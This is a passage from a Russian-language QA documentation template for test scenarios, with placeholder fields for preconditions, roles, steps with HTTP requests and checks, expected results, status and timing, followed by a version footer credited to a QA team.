- Условие 1
- Условие 2

### Участники
- Роль 1
- Роль 2

### Шаги выполнения

#### Шаг 1: Описание

**Запрос**:
[HTTP request]

**Проверки**:
- ✅ Проверка 1
- ✅ Проверка 2

[Повторить для всех шагов]

### Ожидаемый результат сценария
✅ Результат 1  
✅ Результат 2  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_  
**Примечания**: _[Опционально]_
```

---

**Версия документа**: 1.0  
**Последнее обновление**: 31 марта 2026  
**Автор**: QA Team
